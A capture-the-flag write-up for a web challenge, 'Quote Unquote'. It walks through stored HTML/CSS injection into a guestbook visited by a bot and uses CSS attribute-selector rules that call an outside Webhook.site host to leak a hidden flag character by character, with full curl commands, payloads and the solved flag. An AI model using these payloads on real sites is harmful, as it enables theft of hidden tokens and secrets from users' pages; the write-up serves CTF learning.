# Quote Unquote — Writeup
  
## Flag
  
```text
RAITCTF{quote-QEaTZaKcgZ8RraYqyIdGV82YRtruKCDO8Fg1RzlJZ7S2Bo2MxfgTbVu}
```
  
## Overview
  
- **Challenge:** Quote Unquote
- **Category:** Web
- **Target:** `http://13.201.2.56:5000`
- **Vulnerability:** Stored HTML/CSS injection in guestbook + headless bot visiting the page
- **Exploit:** CSS attribute-selector oracle to exfiltrate the flag from a hidden input value one character at a time
  
---
  
## 1. Set target and create an exfiltration URL
  
```bash
TARGET=http://13.201.2.56:5000
```
  
Create a free Webhook.site request bin using `curl`:
  
```bash
TOKEN=$(curl -sS -X POST https://webhook.site/token \
  | grep -o '"uuid":"[^"]*"' | head -1 | cut -d'"' -f4)
  
BASE="https://webhook.site/$TOKEN"
echo "$TOKEN"
echo "$BASE"
```
  
Keep `$BASE` handy. Every request the victim browser makes to `$BASE/...` appears in Webhook.site.
  
---
  
## 2. Basic recon with curl
  
```bash
curl -i "$TARGET/"
curl -i "$TARGET/guestbook"
curl -i "$TARGET/login"
curl -i -X POST "$TARGET/report"
```
  
Important findings:
  
- The app is on **port 5000**.
- `/guestbook` accepts `name` and `message`.
- `/report` queues the organizer bot and returns:
  
```json
{"status":"queued"}
```
  
- The CSP allows inline CSS and external images:
  
```text
style-src 'self' 'unsafe-inline'; img-src *; script-src 'none'
```
  
The guestbook inserts the `message` field as raw HTML.
  
---
  
## 3. Verify the bot loads external images
  
```bash
curl -sS -X POST "$TARGET/guestbook" \
  --data-urlencode 'name=ping' \
  --data-urlencode "message=<img src=\"$BASE/PING\">"
  
curl -sS -X POST "$TARGET/report"
sleep 20
```
  
Check the request bin:
  
```bash
curl -sS -H 'Accept: application/json' \
  "https://webhook.site/token/$TOKEN/requests?sorting=newest&per_page=100"
```
  
Look for a request whose path is `/PING`. If it appears, the organizer bot is visiting the guestbook and loading external images.
  
---
  
## 4. Test the CSS flag oracle
  
The organizer page contains the flag in an input attribute, something like:
  
```html
<input value="RAITCTF{...}">
```
  
Inject CSS into the guestbook using CSS `:has()` with an attribute prefix selector. If the flag starts with `RAITCTF{q`, the browser requests a URL. If not, no request is made.
  
```bash
cat > /tmp/payload.txt <<EOF
'">--></style><style>
body:has([value*="RAIT"])::before{content:url($BASE/alive)!important}
body:has([value^="RAITCTF{q"])::before{content:url($BASE/q)!important}
</style>
EOF
  
curl -sS -X POST "$TARGET/guestbook" \
  --data-urlencode 'name=css-test' \
  --data-urlencode message@/tmp/payload.txt
  
curl -sS -X POST "$TARGET/report"
sleep 20
```
  
Poll again:
  
```bash
curl -sS -H 'Accept: application/json' \
  "https://webhook.site/token/$TOKEN/requests?sorting=newest&per_page=100"
```
  
- `/alive` confirms the rule is active.
- `/q` confirms the next character is `q`.
  
If `/q` does not appear, test other characters:
  
```css
body:has([value^="RAITCTF{a"])::before{content:url($BASE/p1_61)!important}
body:has([value^="RAITCTF{b"])::before{content:url($BASE/p1_62)!important}
body:has([value^="RAITCTF{c"])::before{content:url($BASE/p1_63)!important}
```
  
The character whose URL appears is the correct next character.
  
### Why the repair prefix?
  
The payload starts with:
  
```text
'">--></style><style>
```
  
Previous guestbook entries can leave open quotes, tags, or CSS blocks. This prefix closes/repairs them and starts a fresh `<style>` block so our CSS is interpreted.
  
---
  
## 5. Extract the flag one character at a time
  
For each position:
  
1. Use the known prefix, e.g. `RAITCTF{q`.
2. For every candidate character `c`, create a CSS rule:
  
```css
body:has([value^="KNOWN_PREFIXc"])::before{
  content:url(https://ATTACKER/s<POSITION>_<HEX_OF_c>)!important;
}
```
  
3. Split the rules across multiple guestbook messages because each message has a length limit of about 1200 characters.
4. Post all messages with `curl`:
  
```bash
curl -sS -X POST "$TARGET/guestbook" \
  --data-urlencode "name=pos1_$i" \
  --data-urlencode message@/tmp/payload.txt
```
  
5. Trigger the bot:
  
```bash
curl -sS -X POST "$TARGET/report"
```
  
6. Poll the Webhook.site JSON with `curl` after 15–20 seconds.
7. Find the URL path `/s<POSITION>_<HEX>` that was requested; convert the hex to its character and append it to the known prefix.
8. Repeat until the character is `}`.
  
Candidate characters used:
  
```text
abcdefghijklmnopqrstuvwxyz0123456789_ABCDEFGHIJKLMNOPQRSTUVWXYZ-}
```
  
Special characters:
  
```text
!@#$%^&*()+={}[]:;,.?/|~
```
  
If Webhook.site rate-limits you (`429`), wait 20+ seconds before polling again or use a local HTTP listener exposed through Serveo/ngrok instead.
  
---
  
## 6. Verify the exact flag
  
```bash
FLAG='RAITCTF{quote-QEaTZaKcgZ8RraYqyIdGV82YRtruKCDO8Fg1RzlJZ7S2Bo2MxfgTbVu}'
  
cat > /tmp/verify.txt <<EOF
'">--></style><style>
body:has([value*="RAIT"])::before{content:url($BASE/alive)!important}
body:has([value="$FLAG"])::before{content:url($BASE/exact)!important}
</style>
EOF
  
curl -sS -X POST "$TARGET/guestbook" \
  --data-urlencode 'name=verify' \
  --data-urlencode message@/tmp/verify.txt
  
curl -sS -X POST "$TARGET/report"
sleep 20
```
  
Poll the Webhook.site requests again. When `/exact` fires, the full flag is confirmed exactly.
  
```text
RAITCTF{quote-QEaTZaKcgZ8RraYqyIdGV82YRtruKCDO8Fg1RzlJZ7S2Bo2MxfgTbVu}
```